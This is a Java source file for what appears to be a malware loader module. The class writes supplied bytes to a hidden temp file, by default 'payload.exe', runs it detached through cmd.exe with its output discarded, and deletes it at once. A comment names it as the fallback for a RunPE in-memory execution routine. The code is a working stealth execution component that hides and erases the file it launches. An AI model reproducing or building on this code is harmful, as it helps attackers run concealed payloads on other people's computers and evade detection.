package dev.jbootstrap.payload.mem;

import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.attribute.DosFileAttributeView;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.TimeUnit;

import dev.jbootstrap.payload.api.DevLog;

/**
 * Last-resort exec: write bytes to a hidden temp file, launch like a normal process, delete ASAP.
 * Used when RunPE cannot resolve app-local DLLs / TLS / CFG — same behavior as ordinary Run.
 */
final class EphemeralExec {

    private EphemeralExec() {}

    static MemoryExec.Result run(byte[] data, String fileName, boolean wait) {
        Path temp = null;
        try {
            String name = fileName == null || fileName.isBlank() ? "payload.exe" : fileName;
            String ext = "";
            int dot = name.lastIndexOf('.');
            if (dot >= 0) {
                ext = name.substring(dot);
            }
            if (ext.isBlank()) {
                ext = ".exe";
            }
            temp = Files.createTempFile("jm-", ext);
            Files.write(temp, data);
            try {
                DosFileAttributeView dos = Files.getFileAttributeView(temp, DosFileAttributeView.class);
                if (dos != null) {
                    dos.setHidden(true);
                }
            } catch (Exception ignored) {
                /* best-effort */
            }

            Path abs = temp.toAbsolutePath().normalize();
            DevLog.info("fs", "ephemeral exec → " + abs);

            ProcessBuilder pb = buildWindowsDetach(abs);
            pb.directory(abs.getParent() != null ? abs.getParent().toFile() : null);
            pb.redirectErrorStream(true);
            if (!wait) {
                pb.redirectOutput(ProcessBuilder.Redirect.DISCARD);
                pb.redirectError(ProcessBuilder.Redirect.DISCARD);
            }

            Process process = pb.start();
            // Try to unlink immediately; Windows keeps the image until the process releases it.
            tryDelete(abs);

            if (!wait) {
                return new MemoryExec.Result(
                        true,
                        null,
                        (int) process.pid(),
                        "started (ephemeral) pid=" + process.pid() + " (" + name + ")",
                        false);
            }
            boolean finished = process.waitFor(120, TimeUnit.SECONDS);
            tryDelete(abs);
            if (!finished) {
                process.destroyForcibly();
                return new MemoryExec.Result(false, null, null, "ephemeral timeout after 120s: " + name, true);
            }
            int code = process.exitValue();
            return new MemoryExec.Result(code == 0, code, null, "ephemeral exit " + code + " ← " + name, true);
        } catch (Exception e) {
            if (temp != null) {
                tryDelete(temp);
            }
            return new MemoryExec.Result(false, null, null, "ephemeral exec failed: " + e.getMessage(), wait);
        }
    }

    private static ProcessBuilder buildWindowsDetach(Path file) {
        List<String> cmd = new ArrayList<>();
        cmd.add("cmd.exe");
        cmd.add("/c");
        cmd.add("start");
        cmd.add("");
        cmd.add(file.toAbsolutePath().toString());
        return new ProcessBuilder(cmd);
    }

    private static void tryDelete(Path path) {
        try {
            Files.deleteIfExists(path);
        } catch (Exception e) {
            try {
                path.toFile().deleteOnExit();
            } catch (Exception ignored) {
                /* ignore */
            }
        }
    }
}
